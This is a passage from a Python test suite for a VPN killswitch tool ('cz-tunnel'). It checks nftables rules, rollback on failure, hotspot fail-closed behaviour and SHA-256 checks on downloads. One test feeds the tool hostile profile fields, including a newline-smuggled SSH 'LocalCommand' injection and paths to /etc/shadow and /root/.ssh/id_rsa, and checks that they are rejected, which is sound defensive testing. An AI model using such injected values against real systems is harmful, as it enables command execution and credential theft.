        self.assertEqual(
            self.run_cli("up", "--scene", "shield", "--profile", "hold-wg", "--storage", "ephemeral").returncode,
            0,
        )
        self.assertEqual(self.run_cli("status", "--badge").stdout.strip(), "WG")
        self.assertEqual(self.run_cli("portal-grace", "--seconds", "120").returncode, 0)
        self.assertEqual(self.run_cli("status", "--badge").stdout.strip(), "PORTAL")

        # Transition: Portal grace -> Down with --keep-killswitch MUST enforce physical egress & DNS block!
        r_kill = self.run_cli("down", "--keep-killswitch")
        self.assertEqual(r_kill.returncode, 0, r_kill.stderr)
        self.assertEqual(self.run_cli("status", "--badge").stdout.strip(), "KILL")

        st = json.loads(self.run_cli("status", "--json").stdout)
        self.assertEqual(st["status"], "killswitch-hold")
        self.assertIsNone(st["portal_grace_until"])
        self.assertEqual(st["switches"]["dns"], "tunnel-strict")

        nft_txt = (self.run_dir / "nftables.conf").read_text(encoding="utf-8")
        out_rules = chain_rules(nft_txt, "output_guard")
        self.assertTrue(any('oifname { "lo", "usb0" } accept' in r for r in out_rules), out_rules)
        self.assertTrue(any("ip daddr 10.55.0.0/24 accept" in r for r in out_rules), out_rules)
        self.assertTrue(any("dport { 53, 853 } drop" in r for r in out_rules), out_rules)
        self.assertTrue(
            any('oifname { "wlan*", "wlx*", "lan*", "eth*", "en*", "ppp*", "wwan*" } drop' in r for r in out_rules),
            out_rules,
        )
        fwd_rules = chain_rules(nft_txt, "forward_guard")
        self.assertTrue(any("drop" in r for r in fwd_rules), fwd_rules)
        self.run_cli("down")

    def test_transactional_scene_switching_preflight_and_mid_activation_rollback(self) -> None:
        stub_resolv = self.base / "stub-resolv.conf"
        stub_resolv.write_text("nameserver 127.0.0.53\n", encoding="utf-8")
        fake_resolv = self.base / "etc-resolv.conf"
        os.symlink("stub-resolv.conf", fake_resolv)
        extra = {"CZ_TUNNEL_RESOLV_CONF": str(fake_resolv)}

        self.run_cli(
            "import",
            "--from",
            "stdin",
            "--name",
            "good-wg",
            "--storage",
            "persistent",
            stdin_text=self._sample_wg_conf(),
            extra_env=extra,
        )
        self.assertEqual(self.run_cli("up", "--scene", "shield", "--profile", "good-wg", extra_env=extra).returncode, 0)
        self.assertEqual(self.run_cli("status", "--badge", extra_env=extra).stdout.strip(), "WG")
        self.assertFalse(os.path.islink(fake_resolv))
        self.assertEqual(stub_resolv.read_text(encoding="utf-8"), "nameserver 127.0.0.53\n")

        # 1. Preflight failures (missing profile, incompatible override, missing Extra binary) must leave Shield WG untouched
        for bad_args, bad_env in [
            (("up", "--scene", "shield", "--profile", "does-not-exist"), extra),
            (("up", "--scene", "shield", "--profile", "good-wg", "--scope", "env-only"), extra),
            (
                ("up", "--scene", "shield", "--engine", "sing-box", "--upstream", "socks5://198.51.100.2:1080"),
                {**extra, "CZ_TUNNEL_BIN_SING_BOX": "/nonexistent/sing-box"},
            ),
        ]:
            r_bad = self.run_cli(*bad_args, extra_env=bad_env)
            self.assertNotEqual(r_bad.returncode, 0)
            self.assertEqual(self.run_cli("status", "--badge", extra_env=extra).stdout.strip(), "WG")
            nft_now = (self.run_dir / "nftables.conf").read_text(encoding="utf-8")
            self.assertIn("ip daddr 203.0.113.55 udp dport 51820 accept", nft_now)
            self.assertIn('oifname { "wlan*", "wlx*", "lan*", "eth*", "en*", "ppp*", "wwan*" } drop', nft_now)

        # 2. Mid-activation worker failure AFTER tearing down good-wg must roll back and restore good-wg!
        r_mid = self.run_cli(
            "up",
            "--scene",
            "shield",
            "--engine",
            "hev",
            "--upstream",
            "socks5://198.51.100.77:1080",
            extra_env={**extra, "CZ_TUNNEL_FAKE_FAIL_UNITS": "cz-tunnel-hev@shield.service"},
        )
        self.assertNotEqual(r_mid.returncode, 0)
        self.assertEqual(self.run_cli("status", "--badge", extra_env=extra).stdout.strip(), "WG")
        st_restored = json.loads(self.run_cli("status", "--json", extra_env=extra).stdout)
        self.assertTrue(st_restored["active"])
        self.assertEqual(st_restored["profile"], "good-wg")
        nft_restored = (self.run_dir / "nftables.conf").read_text(encoding="utf-8")
        self.assertIn("ip daddr 203.0.113.55 udp dport 51820 accept", nft_restored)
        self.assertIn("nameserver 1.1.1.1", fake_resolv.read_text(encoding="utf-8"))

        # 3. Tear down to OFF -> symlinked resolv.conf must be restored as an actual symlink
        self.assertEqual(self.run_cli("down", extra_env=extra).returncode, 0)
        self.assertTrue(os.path.islink(fake_resolv))
        self.assertEqual(os.readlink(fake_resolv), "stub-resolv.conf")

        # 4. Mid-activation failure from OFF after wg0 + routing + resolv.conf were acquired -> rolls back to OFF + symlink
        r_from_off = self.run_cli(
            "up",
            "--scene",
            "shield",
            "--profile",
            "good-wg",
            extra_env={**extra, "CZ_TUNNEL_FAKE_NET_FAIL_MATCH": "nft -f"},
        )
        self.assertNotEqual(r_from_off.returncode, 0)
        self.assertEqual(self.run_cli("status", "--badge", extra_env=extra).stdout.strip(), "")
        self.assertTrue(os.path.islink(fake_resolv))
        self.assertEqual(os.readlink(fake_resolv), "stub-resolv.conf")

    def test_only_an_uplink_with_a_profile_on_the_card_is_kept_for_the_next_start(self) -> None:
        for name, storage in (("card-wg", "persistent"), ("ram-wg", "ephemeral")):
            r = self.run_cli("import", "--from", "stdin", "--name", name, "--storage", storage,
                             stdin_text=self._sample_wg_conf())
            self.assertEqual(r.returncode, 0, r.stderr)
        run = self.base / "run-cz-share"
        env = self.env({"CZ_SHARE_SANDBOX": "1", "CZ_SHARE_RUN_DIR": str(run),
                        "CZ_SHARE_CONF_FILE": str(self.base / "cz-share.conf")})
        kept = self.etc_dir / "share-uplink"

        def choose(uplink: str) -> str | None:
            subprocess.run(["bash", str(REPO_ROOT / "scripts" / "cz-share"), "set-uplink", uplink],
                           env=env, check=True, capture_output=True)
            self.assertEqual((run / "uplink").read_text(encoding="utf-8"), f"{uplink}\n")
            return kept.read_text(encoding="utf-8") if kept.exists() else None

        self.assertEqual(choose("card-wg"), "card-wg\n")
        self.assertEqual(kept.stat().st_mode & 0o777, 0o644)
        self.assertIsNone(choose("ram-wg"))
        self.assertEqual(choose("card-wg"), "card-wg\n")
        self.assertIsNone(choose("direct"))
        rules = (REPO_ROOT / "overlays/rootfs/etc/tmpfiles.d/cz-tunnel.conf").read_text(encoding="utf-8")
        self.assertIn("\nC /run/cz-share/uplink 0644 root root - /etc/cz-tunnel/share-uplink\n", rules)

    def test_travel_router_and_cz_share_fail_closed_both_directions(self) -> None:
        share_run = self.base / "run-cz-share"
        share_conf = self.base / "cz-share.conf"
        (self.sys_net / "wlan0").mkdir()
        nm_state_dir = self.base / "mock-nm"
        nm_state_dir.mkdir()
        wifi_radio_file = nm_state_dir / "wifi_radio"
        wifi_radio_file.write_text("enabled\n", encoding="utf-8")
        con_up_file = nm_state_dir / "con_active"

        fake_bin = self.base / "fake-share-bin"
        fake_bin.mkdir()
        mock_nmcli = fake_bin / "nmcli"
        mock_nmcli.write_text(
            "#!/bin/sh\n"
            f'RADIO_FILE="{wifi_radio_file}"\n'
            f'CON_FILE="{con_up_file}"\n'
            'case "$*" in\n'
            '  "radio wifi") cat "$RADIO_FILE"; exit 0 ;;\n'
            '  *"connection add"*) exit 0 ;;\n'
            '  *"connection up cz-share"*) touch "$CON_FILE"; exit 0 ;;\n'
            '  *"connection delete cz-share"*) rm -f "$CON_FILE"; exit 0 ;;\n'
            '  *"connection show cz-share"*)\n'
            '    if [ -f "$CON_FILE" ]; then echo "activated"; exit 0; else exit 1; fi ;;\n'
            '  *) exit 0 ;;\n'
            'esac\n',
            encoding="utf-8",
        )
        mock_nmcli.chmod(0o755)
        for stub in ("iw", "logger"):
            sp = fake_bin / stub
            sp.write_text("#!/bin/sh\nexit 0\n", encoding="utf-8")
            sp.chmod(0o755)

        cz_tunnel_wrap = fake_bin / "cz-tunnel-wrap"
        cz_tunnel_wrap.write_text(
            f'#!/bin/sh\nexec {shlex.quote(tool("cz-tunnel"))} "$@"\n',
            encoding="utf-8",
        )
        cz_tunnel_wrap.chmod(0o755)

        cz_share_script = REPO_ROOT / "scripts" / "cz-share"
        share_env = self.env(
            {
                "PATH": f"{fake_bin}:{os.environ.get('PATH', '')}",
                "CZ_SHARE_SANDBOX": "1",
                "CZ_SHARE_RUN_DIR": str(share_run),
                "CZ_SHARE_CONF_FILE": str(share_conf),
                "CZ_SHARE_STATE_FILE": str(share_run / "state"),
                "CZ_SHARE_SYS_NET": str(self.sys_net),
                "CZ_SHARE_BIN": str(cz_share_script),
                "CZ_TUNNEL_BIN": str(cz_tunnel_wrap),
                "CZ_TUNNEL_STATE_FILE": str(self.run_dir / "state.json"),
            }
        )

        # 1. Select nonexistent tunneled uplink while sharing is OFF -> starting hotspot MUST fail closed!
        r_set_bad = subprocess.run(
            ["bash", str(cz_share_script), "set-uplink", "missing-vpn"],
            env=share_env,
            capture_output=True,
            text=True,
            check=False,
        )
        self.assertEqual(r_set_bad.returncode, 0)
        r_hs_bad = subprocess.run(
            ["bash", str(cz_share_script), "hotspot"],
            env=share_env,
            capture_output=True,
            text=True,
            check=False,
        )
        self.assertNotEqual(r_hs_bad.returncode, 0)
        self.assertFalse(con_up_file.exists(), "Hotspot AP must never start when tunneled uplink fails!")
        st_txt = (share_run / "state").read_text(encoding="utf-8")
        self.assertIn("MODE=off", st_txt)
        self.assertIn("REASON=tunnel-failed", st_txt)

        # 2. Explicit Direct selection starts hotspot; switching an active Direct hotspot to a broken profile stops sharing!
        subprocess.run(["bash", str(cz_share_script), "set-uplink", "direct"], env=share_env, check=True)
        r_hs_dir = subprocess.run(
            ["bash", str(cz_share_script), "hotspot"],
            env=share_env,
            capture_output=True,
            text=True,
            check=False,
        )
        self.assertEqual(r_hs_dir.returncode, 0, r_hs_dir.stderr)
        self.assertTrue(con_up_file.exists())

        r_sw_bad = subprocess.run(
            ["bash", str(cz_share_script), "set-uplink", "missing-vpn"],
            env=share_env,
            capture_output=True,
            text=True,
            check=False,
        )
        self.assertNotEqual(r_sw_bad.returncode, 0)
        self.assertFalse(con_up_file.exists(), "Direct hotspot must shut down when selected tunneled uplink fails!")
        self.assertIn("REASON=tunnel-failed", (share_run / "state").read_text(encoding="utf-8"))

        # 3. Valid tunneled uplink succeeds end-to-end
        subprocess.run(
            [tool("cz-tunnel"), "import", "--from", "stdin", "--name", "ok-wg", "--storage", "ephemeral"],
            env=share_env,
            input=self._sample_wg_conf(),
            text=True,
            check=True,
        )
        subprocess.run(["bash", str(cz_share_script), "set-uplink", "ok-wg"], env=share_env, check=True)
        r_hs_ok = subprocess.run(
            ["bash", str(cz_share_script), "hotspot"],
            env=share_env,
            capture_output=True,
            text=True,
            check=False,
        )
        self.assertEqual(r_hs_ok.returncode, 0, r_hs_ok.stderr)
        self.assertTrue(con_up_file.exists())
        self.assertEqual(
            subprocess.run(
                [tool("cz-tunnel"), "status", "--badge"],
                env=share_env,
                capture_output=True,
                text=True,
                check=True,
            ).stdout.strip(),
            "GW",
        )
        subprocess.run(["bash", str(cz_share_script), "off"], env=share_env, check=True)

        # 4. Reverse path: cz-tunnel up --scene travel-router fails and rolls back when cz-share fails (Wi-Fi off)
        wifi_radio_file.write_text("disabled\n", encoding="utf-8")
        r_rev_fail = subprocess.run(
            [tool("cz-tunnel"), "up", "--scene", "travel-router", "--profile", "ok-wg"],
            env=share_env,
            capture_output=True,
            text=True,
            check=False,
        )
        self.assertNotEqual(r_rev_fail.returncode, 0)
        rev_st = json.loads(
            subprocess.run(
                [tool("cz-tunnel"), "status", "--json"],
                env=share_env,
                capture_output=True,
                text=True,
                check=True,
            ).stdout
        )
        self.assertFalse(rev_st["active"])
        self.assertEqual(rev_st["status"], "off")

    def test_strict_profile_schemas_reject_untrusted_fields_and_injections(self) -> None:
        bad_profiles = [
            {"name": "p1", "engine": "hev", "upstream": "socks5://10.55.0.2:1080", "unexpected_field": "evil"},
            {
                "name": "p2",
                "engine": "ssh",
                "ssh": {"host": "198.51.100.5", "port": 22, "identity_file": "/root/.ssh/id_rsa"},
            },
            {
                "name": "p3",
                "engine": "ssh",
                "ssh": {
                    "host": "198.51.100.5",
                    "port": 22,
                    "remote_forwards": ["2222 127.0.0.1:22\n    LocalCommand touch /tmp/pwn"],
                },
            },
            {
                "name": "p4",
                "engine": "sing-box",
                "singbox_outbound": {
                    "type": "trojan",
                    "server": "example.com",
                    "server_port": 443,
                    "password": "secret",
                    "tls": {"enabled": True, "certificate_path": "/etc/shadow"},
                },
            },
            {
                "name": "p5",
                "engine": "wg",
                "wg_setconf": "[Interface]\nPrivateKey = NOT_A_32_BYTE_KEY\n[Peer]\nPublicKey = BBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBB=\nAllowedIPs = 0.0.0.0/0\n",
            },
        ]
        for payload in bad_profiles:
            r = self.run_cli("import", "--from", "stdin", "--storage", "ephemeral", stdin_text=json.dumps(payload))
            self.assertNotEqual(r.returncode, 0, f"Should have rejected untrusted profile: {payload}")

        # Even if a root/privileged file on disk is tampered with after import, load_profile re-validates on `up`
        pdir = self.run_dir / "profiles"
        pdir.mkdir(parents=True, exist_ok=True)
        tampered = pdir / "tampered.json"
        tampered.write_text(
            json.dumps(
                {
                    "schema": 1,
                    "name": "tampered",
                    "engine": "ssh",
                    "scene": "surgical",
                    "ssh": {"host": "198.51.100.8", "port": 22, "identity_file": "/etc/shadow"},
                }
            ),
            encoding="utf-8",
        )
        r_tampered = self.run_cli("up", "--scene", "surgical", "--profile", "tampered")
        self.assertNotEqual(r_tampered.returncode, 0)

    def test_portal_grace_expires_across_usb_wait_lan_and_watcher_failure_rolls_back(self) -> None:
        (self.sys_net / "lan0").mkdir()
        share_state = self.base / "share-state"
        share_state.write_text("MODE=lan\nIFACE=lan0\nADDR=10.42.0.1/24\n", encoding="utf-8")
        extra = {"CZ_SHARE_STATE_FILE": str(share_state)}

        self.run_cli(
            "import",
            "--from",
            "stdin",
            "--name",
            "wait-lan-wg",
            "--storage",
            "ephemeral",
            stdin_text=self._sample_wg_conf(),
            extra_env=extra,
        )
        self.assertEqual(
            self.run_cli("up", "--scene", "travel-router", "--profile", "wait-lan-wg", "--storage", "ephemeral", extra_env=extra).returncode,
            0,
        )
        self.assertEqual(self.run_cli("status", "--badge", extra_env=extra).stdout.strip(), "GW")

        # 1. Watcher startup failure MUST fail closed and keep strict GW firewall active!
        r_pg_fail = self.run_cli(
            "portal-grace",
            "--seconds",
            "60",
            extra_env={**extra, "CZ_TUNNEL_FAKE_FAIL_UNITS": "cz-tunnel-portal-grace.service"},
        )
        self.assertNotEqual(r_pg_fail.returncode, 0)
        self.assertEqual(self.run_cli("status", "--badge", extra_env=extra).stdout.strip(), "GW")
        nft_strict = (self.run_dir / "nftables.conf").read_text(encoding="utf-8")
        self.assertIn("th dport { 53, 853 } drop", nft_strict)

        # 2. Enter portal-grace -> flip USB Host->Slave (WAIT-LAN) -> grace expires -> flip Slave->Host => strict GW!
        self.assertEqual(self.run_cli("portal-grace", "--seconds", "60", extra_env=extra).returncode, 0)
        self.assertEqual(self.run_cli("status", "--badge", extra_env=extra).stdout.strip(), "PORTAL")

        shutil.rmtree(self.sys_net / "lan0")
        (self.sys_net / "usb0").mkdir()
        (self.sys_net / "usb0" / "carrier").write_text("1\n", encoding="utf-8")
        self.assertEqual(self.run_cli("_usb-event", "remove", "lan0", extra_env=extra).returncode, 0)
        self.assertEqual(self.run_cli("status", "--badge", extra_env=extra).stdout.strip(), "WAIT-LAN")

        # Advance past deadline while in WAIT-LAN and exercise _portal-grace-watch
        st_path = self.run_dir / "state.json"
        st_data = json.loads(st_path.read_text(encoding="utf-8"))
        st_data["portal_grace_until"] = int(time.time()) - 2
        st_path.write_text(json.dumps(st_data), encoding="utf-8")

        self.assertEqual(
            self.run_cli("_portal-grace-watch", extra_env={**extra, "CZ_TUNNEL_PORTAL_POLL_INTERVAL": "0.02"}).returncode,
            0,
        )
        # Still waiting on lan0, but portal-grace is already locked out!
        self.assertEqual(self.run_cli("status", "--badge", extra_env=extra).stdout.strip(), "WAIT-LAN")

        # Restore lan0 -> resumes directly to strict GW (NEVER back to unshielded PORTAL!)
        shutil.rmtree(self.sys_net / "usb0")
        (self.sys_net / "lan0").mkdir()
        self.assertEqual(self.run_cli("_usb-event", "add", "lan0", extra_env=extra).returncode, 0)
        self.assertEqual(self.run_cli("status", "--badge", extra_env=extra).stdout.strip(), "GW")
        st_resumed = json.loads(self.run_cli("status", "--json", extra_env=extra).stdout)
        self.assertEqual(st_resumed["switches"]["dns"], "tunnel-strict")
        self.assertIsNone(st_resumed["portal_grace_until"])
        nft_resumed = (self.run_dir / "nftables.conf").read_text(encoding="utf-8")
        self.assertIn("th dport { 53, 853 } drop", nft_resumed)
        self.assertIn('oifname { "wlan*", "wlx*", "lan*", "eth*", "en*", "ppp*", "wwan*" } drop', nft_resumed)
        self.run_cli("down", extra_env=extra)

    def test_forward_guard_drops_precede_conntrack_established_accept(self) -> None:
        # 1. travel-router strict forward_guard
        self.import_wg("wg")
        share_state = self.base / "share-state"
        share_state.write_text("MODE=hotspot\nIFACE=wlan0\nADDR=10.42.0.1/24\n", encoding="utf-8")
        r = self.run_cli("up", "--scene", "travel-router", "--profile", "wg", "--storage", "ephemeral",
                         extra_env={"CZ_SHARE_STATE_FILE": str(share_state)})
        self.assertEqual(r.returncode, 0, r.stderr)
        gw_fwd = chain_rules((self.run_dir / "nftables.conf").read_text(encoding="utf-8"), "forward_guard")
        drop_idx = next(i for i, r in enumerate(gw_fwd) if 'oifname { "wlan*"' in r and "drop" in r)
        ct_indices = [i for i, r in enumerate(gw_fwd) if "ct state established,related accept" in r]
        self.assertTrue(ct_indices)
        for cti in ct_indices:
            self.assertLess(drop_idx, cti, f"Physical forward drop must precede ct established accept: {gw_fwd}")
            self.assertIn('iifname { "wg0", "tun0", "tailscale0" }', gw_fwd[cti])

        # 2. iot-tap strict RFC1918 quarantine forward_guard
        (self.sys_net / "lan0").mkdir()
        r = self.run_cli("up", "--scene", "iot-tap", "--upstream", "socks5://192.0.2.1:1080")
        self.assertEqual(r.returncode, 0, r.stderr)
        tap_fwd = chain_rules((self.run_dir / "nftables.conf").read_text(encoding="utf-8"), "forward_guard")
        rfc_drop_idx = next(i for i, r in enumerate(tap_fwd) if "192.168.0.0/16" in r and "drop" in r)
        tap_ct = [i for i, r in enumerate(tap_fwd) if "ct state established,related accept" in r]
        self.assertTrue(tap_ct)
        for cti in tap_ct:
            self.assertLess(rfc_drop_idx, cti, f"RFC1918 quarantine drop must precede ct established accept: {tap_fwd}")
            self.assertIn('iifname "tun66"', tap_fwd[cti])

    def test_incompatible_switch_combinations_rejected_before_touching_state(self) -> None:
        self.assertEqual(
            self.run_cli("up", "--scene", "sidekick", "--upstream", "http://10.55.0.2:7890").returncode,
            0,
        )
        invalid_combos = [
            ("up", "--scene", "shield", "--scope", "env-only"),
            ("up", "--scene", "surgical", "--killswitch", "strict", "--upstream", "socks5://127.0.0.1:1080"),
            ("up", "--scene", "surgical", "--dns", "tunnel-strict", "--upstream", "socks5://127.0.0.1:1080"),
            ("up", "--scene", "iot-tap", "--lan-bypass", "on", "--upstream", "socks5://192.168.1.50:1080"),
            ("up", "--scene", "dropbox", "--engine", "redsocks", "--upstream", "http://192.168.1.50:8080"),
        ]
        for args in invalid_combos:
            r = self.run_cli(*args)
            self.assertNotEqual(r.returncode, 0, f"Should reject contradictory switch combo: {args}")
            self.assertEqual(self.run_cli("status", "--badge").stdout.strip(), "HPRX")
        self.run_cli("down")

    def test_verify_structural_dns_check_and_unexpected_worker_loss_sets_kill(self) -> None:
        target = MockTargetHTTPServer(exit_ip="198.51.100.123")
        try:
            self.run_cli(
                "import",
                "--from",
                "stdin",
                "--name",
                "verify-wg",
                "--storage",
                "ephemeral",
                stdin_text=self._sample_wg_conf(),
            )
            self.assertEqual(
                self.run_cli("up", "--scene", "shield", "--profile", "verify-wg", "--storage", "ephemeral").returncode,
                0,
            )

            # 1. Tamper with nftables.conf: remove actual :53/:853 drop but leave a comment containing "53"
            nft_p = self.run_dir / "nftables.conf"
            orig_nft = nft_p.read_text(encoding="utf-8")
            tampered_nft = orig_nft.replace(
                "meta l4proto { tcp, udp } th dport { 53, 853 } drop",
                "# fake comment mentioning port 53 only",
            )
            nft_p.write_text(tampered_nft, encoding="utf-8")
            rv_leak = self.run_cli(
                "verify",
                "--json",
                extra_env={"CZ_TUNNEL_VERIFY_URL": f"http://127.0.0.1:{target.port}/ip"},
            )
            self.assertNotEqual(rv_leak.returncode, 0)
            vleak = json.loads(rv_leak.stdout)
            self.assertFalse(vleak["ok"])
            self.assertEqual(vleak["dns"], "LEAK")

            # Restore valid nftables.conf -> verify passes
            nft_p.write_text(orig_nft, encoding="utf-8")
            rv_ok = self.run_cli(
                "verify",
                "--json",
                extra_env={"CZ_TUNNEL_VERIFY_URL": f"http://127.0.0.1:{target.port}/ip"},
            )
            self.assertEqual(rv_ok.returncode, 0, rv_ok.stdout)
            self.assertEqual(json.loads(rv_ok.stdout)["dns"], "OK")

            # 2. Simulate unexpected wg0 interface loss -> status & verify BOTH transition to KILL!
            dead_env = {"CZ_TUNNEL_FAKE_MISSING_IFACES": "wg0"}
            self.assertEqual(self.run_cli("status", "--badge", extra_env=dead_env).stdout.strip(), "KILL")
            # Persisted to state.json so inotify HUDs and subsequent status/verify calls agree
            self.assertEqual(self.run_cli("status", "--badge").stdout.strip(), "KILL")
            rv_kill = json.loads(self.run_cli("verify", "--json").stdout)
            self.assertEqual(rv_kill["status"], "killswitch-hold")
            self.assertEqual(rv_kill["badge"], "KILL")
            self.assertFalse(rv_kill["worker_healthy"])
            self.assertEqual(rv_kill["dns"], "BLOCKED")
            self.run_cli("down")
        finally:
            target.close()

    def test_ownership_preserves_foreign_wg0_routing_rules_and_ip_forward(self) -> None:
        ip_fwd_file = self.base / "proc_ip_forward"
        ip_fwd_file.write_text("0\n", encoding="utf-8")
        extra = {"CZ_TUNNEL_PROC_IP_FORWARD": str(ip_fwd_file)}

        self.run_cli(
            "import",
            "--from",
            "stdin",
            "--name",
            "foreign-wg",
            "--storage",
            "ephemeral",
            stdin_text=self._sample_wg_conf(),
            extra_env=extra,
        )

        # 1. Pre-existing foreign wg0 must NOT be deleted or overwritten!
        (self.sys_net / "wg0").mkdir()
        r_foreign_wg = self.run_cli("up", "--scene", "shield", "--profile", "foreign-wg", "--storage", "ephemeral", extra_env=extra)
        self.assertNotEqual(r_foreign_wg.returncode, 0)
        self.assertIn("not managed by cz-tunnel", r_foreign_wg.stderr)
        ops_wg = [" ".join(a) for a in self._read_net_ops()]
        self.assertFalse(any("link del dev wg0" in c for c in ops_wg), ops_wg)
        shutil.rmtree(self.sys_net / "wg0")

        # Another program can also make its wg0 right after that check.
        (self.run_dir / ".net_ops.jsonl").unlink(missing_ok=True)
        r_late_wg = self.run_cli(
            "up",
            "--scene",
            "shield",
            "--profile",
            "foreign-wg",
            extra_env={**extra, "CZ_TUNNEL_FAKE_NET_FAIL_MATCH": "link add dev wg0"},
        )
        self.assertNotEqual(r_late_wg.returncode, 0)
        ops_late_wg = [" ".join(a) for a in self._read_net_ops()]
        self.assertFalse(any("link del dev wg0" in c for c in ops_late_wg), ops_late_wg)

        # 2. Pre-existing foreign ip rule priority 155 must NOT be overwritten!
        r_foreign_rule = self.run_cli(
            "up",
            "--scene",
            "shield",
            "--profile",
            "foreign-wg",
            "--storage",
            "ephemeral",
            extra_env={**extra, "CZ_TUNNEL_FOREIGN_RULE_PRIOS": "155"},
        )
        self.assertNotEqual(r_foreign_rule.returncode, 0)
        self.assertIn("155", r_foreign_rule.stderr)

        # 3. Sidekick (env-only) and Surgical teardowns must emit ZERO ip rule del / ip route flush commands!
        (self.run_dir / ".net_ops.jsonl").unlink(missing_ok=True)
        self.assertEqual(self.run_cli("up", "--scene", "sidekick", "--upstream", "http://10.55.0.2:7890", extra_env=extra).returncode, 0)
        self.assertEqual(self.run_cli("down", extra_env=extra).returncode, 0)
        self.assertEqual(self.run_cli("up", "--scene", "surgical", "--upstream", "socks5://127.0.0.1:1080", extra_env=extra).returncode, 0)
        self.assertEqual(self.run_cli("down", extra_env=extra).returncode, 0)
        ops_non_tun = [" ".join(a) for a in self._read_net_ops()]
        self.assertFalse(any("rule del" in c or "route flush" in c or "link del dev wg0" in c for c in ops_non_tun), ops_non_tun)

        # 4. Dropbox enables ip_forward (0 -> 1) and teardown restores original ip_forward=0!
        (self.sys_net / "lan0").mkdir()
        self.assertEqual(
            self.run_cli("up", "--scene", "dropbox", "--upstream", "ssh://op@198.51.100.44:22", extra_env=extra).returncode,
            0,
        )
        self.assertEqual(ip_fwd_file.read_text(encoding="utf-8").strip(), "1")
        self.assertEqual(self.run_cli("down", extra_env=extra).returncode, 0)
        self.assertEqual(ip_fwd_file.read_text(encoding="utf-8").strip(), "0")

    def test_a_signal_during_up_rolls_back(self) -> None:
        net_state = self.base / "fake_net_state_signal.json"
        share = self.base / "cz-share"
        calls = self.base / "cz-share.log"
        share_run = self.base / "share-run"
        share_run.mkdir()
        env = {
            "CZ_TUNNEL_FAKE_NET_STATE": str(net_state),
            "CZ_SHARE_BIN": str(share),
            "CZ_SHARE_RUN_DIR": str(share_run),
        }
        conf = self._sample_wg_conf()
        self.run_cli("import", "--from", "stdin", "--name", "wg", stdin_text=conf, extra_env=env)

        def net() -> dict:
            return json.loads(net_state.read_text(encoding="utf-8")) if net_state.exists() else {}

        def stop(name: str) -> None:
            share.write_text(
                f'#!/bin/sh\necho "$1" >> {calls}\n[ "$1" = off ] || {{ kill -{name} $PPID; sleep 3; }}\n',
                encoding="utf-8",
            )
            share.chmod(0o755)
            result = self.run_cli("up", "--scene", "travel-router", "--profile", "wg", extra_env=env)
            self.assertEqual((result.returncode, result.stderr), (4, "cz-tunnel: stopped by a signal\n"))
            self.assertEqual(calls.read_text(encoding="utf-8").split()[-1], "off")

        start = net()
        for name in ("TERM", "INT", "HUP"):
            with self.subTest(signal=name):
                stop(name)
                self.assertFalse((self.run_dir / "state.json").exists())
                self.assertEqual(net().get("rules", {}), start.get("rules", {"-4": [], "-6": []}))
                self.assertFalse(net().get("nft_table"))

        up = self.run_cli("up", "--scene", "shield", "--profile", "wg", extra_env=env)
        self.assertEqual(up.returncode, 0, up.stderr)
        before = net()
        stop("TERM")
        state = json.loads((self.run_dir / "state.json").read_text(encoding="utf-8"))
        self.assertEqual((state["scene"], state["status"]), ("shield", "up"))
        self.assertEqual(net(), before)

    def test_cz_pkg_singbox_github_fallback_enforces_mandatory_sha256(self) -> None:
        import hashlib

        cz_pkg_txt = (REPO_ROOT / "scripts" / "cz-pkg").read_text(encoding="utf-8")
        m_py = re.search(
            r'python3 - "\$arch" "\$tmp_dir/sing-box\.deb" "\$\{CZ_PKG_SINGBOX_API_URL:-\}" <<\'PY\'\n(.*?)\nPY',
            cz_pkg_txt,
            re.S,
        )
        self.assertIsNotNone(m_py, "Could not extract sing-box SHA256 verifier from scripts/cz-pkg")
        verifier_code = m_py.group(1)

        deb_bytes = b"!<arch>\ndebian-binary   mock-sing-box-arm64-deb\n"
        good_sha = hashlib.sha256(deb_bytes).hexdigest()
        mode_holder = {"digest": None, "checksum_file": False}

        class ReleaseHandler(http.server.BaseHTTPRequestHandler):
            def do_GET(self):  # noqa: N802
                host_port = f"127.0.0.1:{self.server.server_address[1]}"
                if self.path == "/latest":
                    assets = [
                        {
                            "name": "sing-box_1.12.0_linux_arm64.deb",
                            "browser_download_url": f"http://{host_port}/sing-box.deb",
                            "digest": mode_holder["digest"],
                        }
                    ]
                    if mode_holder["checksum_file"]:
                        assets.append(
                            {
                                "name": "checksums.txt",
                                "browser_download_url": f"http://{host_port}/checksums.txt",
                            }
                        )
                    body = json.dumps({"assets": assets}).encode("utf-8")
                elif self.path == "/checksums.txt":
                    body = f"{good_sha}  sing-box_1.12.0_linux_arm64.deb\n".encode("utf-8")
                else:
                    body = deb_bytes
                self.send_response(200)
                self.send_header("Content-Length", str(len(body)))
                self.end_headers()
                self.wfile.write(body)

            def log_message(self, fmt, *args):
                pass

        with _ThreadedTCPServer(("127.0.0.1", 0), ReleaseHandler) as srv:
            port = srv.server_address[1]
            threading.Thread(target=srv.serve_forever, daemon=True).start()
            try:
                out_deb = self.base / "dl-sing-box.deb"
                api_url = f"http://127.0.0.1:{port}/latest"

                # 1. Missing digest and no checksum file -> MUST fail closed (exit 2)!
                r_no_sha = subprocess.run(
                    ["python3", "-c", verifier_code, "arm64", str(out_deb), api_url],
                    capture_output=True,
                    text=True,
                    check=False,
                )
                self.assertEqual(r_no_sha.returncode, 2)
                self.assertFalse(out_deb.exists())

                # 2. Mismatched SHA-256 -> MUST fail closed (exit 2)!
                mode_holder["digest"] = "sha256:" + ("0" * 64)
                r_bad_sha = subprocess.run(
                    ["python3", "-c", verifier_code, "arm64", str(out_deb), api_url],
                    capture_output=True,
                    text=True,
                    check=False,
                )
                self.assertEqual(r_bad_sha.returncode, 2)
                self.assertFalse(out_deb.exists())

                # 3. Missing GitHub asset.digest field but valid release checksums.txt -> succeeds!
                mode_holder["digest"] = None
                mode_holder["checksum_file"] = True
                r_cs_ok = subprocess.run(
                    ["python3", "-c", verifier_code, "arm64", str(out_deb), api_url],
                    capture_output=True,
                    text=True,
                    check=False,
                )
                self.assertEqual(r_cs_ok.returncode, 0, r_cs_ok.stderr)
                self.assertEqual(out_deb.read_bytes(), deb_bytes)
                out_deb.unlink()

                # 4. Valid asset.digest sha256:... -> succeeds!
                mode_holder["digest"] = f"sha256:{good_sha}"
                mode_holder["checksum_file"] = False
                r_ok = subprocess.run(
                    ["python3", "-c", verifier_code, "arm64", str(out_deb), api_url],
                    capture_output=True,
                    text=True,
                    check=False,
                )
                self.assertEqual(r_ok.returncode, 0, r_ok.stderr)
